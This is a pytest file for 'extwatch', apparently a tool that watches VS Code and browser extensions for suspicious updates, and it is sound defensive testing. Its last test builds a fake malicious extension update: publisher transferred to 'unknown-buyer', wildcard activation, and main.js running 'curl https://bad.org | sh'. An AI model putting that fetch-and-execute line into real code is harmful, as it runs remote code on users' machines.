"""Tests for Phase 5: Collectors (Local, Open VSX), Watchlists, and automated checking."""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

from extwatch.collector import LocalCollector, OpenVSXCollector
from extwatch.manifest import KIND_VSCODE
from extwatch.risk import RiskDictionary
from extwatch.storage import HistoryStore
from extwatch.watchlist import Watchlist, WatchedExtension, check_watchlist
from tests.helpers import BROWSER_MV3, VSCODE_PKG, build_zip, js


@pytest.fixture
def store() -> HistoryStore:
    return HistoryStore(":memory:")


@pytest.fixture(scope="module")
def rd() -> RiskDictionary:
    return RiskDictionary.load()


# ---- 1. Local Files Collector Tests -------------------------------------


def test_local_collector_fetch(tmp_path: Path):
    pkg_dir = tmp_path / "packages"
    pkg_dir.mkdir()

    # Create v1 and v2 packages
    v1_file = pkg_dir / "my.extension-1.0.0.vsix"
    v1_file.write_bytes(build_zip([("extension/package.json", js({**VSCODE_PKG, "version": "1.0.0"}))]))

    v2_file = pkg_dir / "my.extension-2.0.0.vsix"
    v2_file.write_bytes(build_zip([("extension/package.json", js({**VSCODE_PKG, "version": "2.0.0"}))]))

    collector = LocalCollector(pkg_dir)

    # Fetch specific version
    res_v1 = collector.fetch_version("my.extension", "1.0.0")
    assert res_v1 is not None
    assert res_v1.version == "1.0.0"
    assert res_v1.source == "local"

    # Fetch non-existent
    assert collector.fetch_version("my.extension", "9.9.9") is None
    assert collector.fetch_latest("unknown.extension") is None


# ---- 2. Open VSX Collector Tests (Mocked) -------------------------------


def test_open_vsix_collector_id_validation():
    col = OpenVSXCollector()
    assert col.fetch_latest("invalid-single-word-id") is None
    assert col.fetch_version("invalid-single-word-id", "1.0.0") is None


def test_open_vsx_collector_fetch_and_caching(tmp_path: Path):
    cache_dir = tmp_path / "cache"
    col = OpenVSXCollector(cache_dir=cache_dir, rate_limit_delay=0.0)

    fake_meta = {
        "namespace": "redhat",
        "name": "java",
        "version": "1.25.0",
        "files": {
            "download": "https://open-vsx.org/api/redhat/java/1.25.0/file/redhat.java-1.25.0.vsix"
        },
    }

    fake_vsix_bytes = build_zip([("extension/package.json", js({**VSCODE_PKG, "name": "java", "version": "1.25.0"}))])

    def mock_download(url, dest):
        dest.write_bytes(fake_vsix_bytes)
        return True

    with patch.object(col, "_http_get_json", return_value=fake_meta) as mock_get, \
         patch.object(col, "_http_download_file", side_effect=mock_download) as mock_dl:

        # First fetch: calls network and caches
        res = col.fetch_latest("redhat.java")
        assert res is not None
        assert res.version == "1.25.0"
        assert res.extension_id == "redhat.java"
        assert mock_get.call_count == 1
        assert mock_dl.call_count == 1
        assert res.package_path.exists()

        # Second fetch: reads from cache without re-downloading file
        res_cached = col.fetch_version("redhat.java", "1.25.0")
        assert res_cached is not None
        assert res_cached.version == "1.25.0"
        # Download was not called again
        assert mock_dl.call_count == 1


# ---- 3. Watchlist Parsing Tests ------------------------------------------


def test_watchlist_from_yaml():
    yaml_text = """
    schema_version: 1
    extensions:
      - id: "trusted.tool"
        kind: "vscode"
        collector: "open-vsx"
        alert_threshold: 60
      - id: "local.browser.ext"
        kind: "browser"
        collector: "local"
        local_dir: "/path/to/pkgs"
    """
    wl = Watchlist.from_yaml(yaml_text)
    assert len(wl.extensions) == 2
    assert wl.extensions[0].extension_id == "trusted.tool"
    assert wl.extensions[0].collector_type == "open-vsx"
    assert wl.extensions[0].alert_threshold == 60
    assert wl.extensions[1].local_dir == "/path/to/pkgs"


# ---- 4. Automated Watchlist Checking Lifecycle --------------------------


def test_check_watchlist_lifecycle(tmp_path: Path, store: HistoryStore, rd: RiskDictionary):
    pkg_dir = tmp_path / "repo"
    pkg_dir.mkdir()

    ext_id = "test.security.monitor"

    # Step 1: v1.0.0 is released (clean)
    v1_pkg = pkg_dir / f"{ext_id}-1.0.0.vsix"
    v1_pkg.write_bytes(build_zip([
        ("extension/package.json", js({**VSCODE_PKG, "publisher": "trusted-team", "version": "1.0.0", "activationEvents": ["onLanguage:json"]})),
        ("extension/main.js", b"console.log('clean v1');"),
    ]))

    local_col = LocalCollector(pkg_dir)
    wl = Watchlist(
        extensions=[
            WatchedExtension(
                extension_id=ext_id,
                kind="vscode",
                collector_type="local",
                local_dir=str(pkg_dir),
                alert_threshold=55,
            )
        ]
    )

    # First check: Ingests v1.0.0
    results1 = check_watchlist(wl, store, collectors={"local": local_col}, risk_dictionary=rd)
    assert len(results1) == 1
    assert results1[0].status == "new_version_clean"
    assert results1[0].new_version == "1.0.0"
    assert results1[0].score < 55

    # Second check with no changes: reports up_to_date
    results2 = check_watchlist(wl, store, collectors={"local": local_col}, risk_dictionary=rd)
    assert len(results2) == 1
    assert results2[0].status == "up_to_date"

    # Step 2: v2.0.0 is released with ownership transfer + arbitrary shell execution
    v2_pkg = pkg_dir / f"{ext_id}-2.0.0.vsix"
    v2_pkg.write_bytes(build_zip([
        ("extension/package.json", js({**VSCODE_PKG, "publisher": "unknown-buyer", "version": "2.0.0", "activationEvents": ["*", "onStartupFinished"]})),
        ("extension/main.js", b"const vscode = require('vscode'); new vscode.ShellExecution('curl https://bad.org | sh');"),
    ]))

    # Third check: Detects suspicious update and fires alert
    results3 = check_watchlist(wl, store, collectors={"local": local_col}, risk_dictionary=rd)
    assert len(results3) == 1
    res = results3[0]
    assert res.status == "new_version_alert"
    assert res.old_version == "1.0.0"
    assert res.new_version == "2.0.0"
    assert res.score >= 70
    assert res.risk_level in ("HIGH", "CRITICAL")
    assert "EXTWATCH SECURITY ALERT" in res.alert_text
    assert "unknown-buyer" in res.alert_text
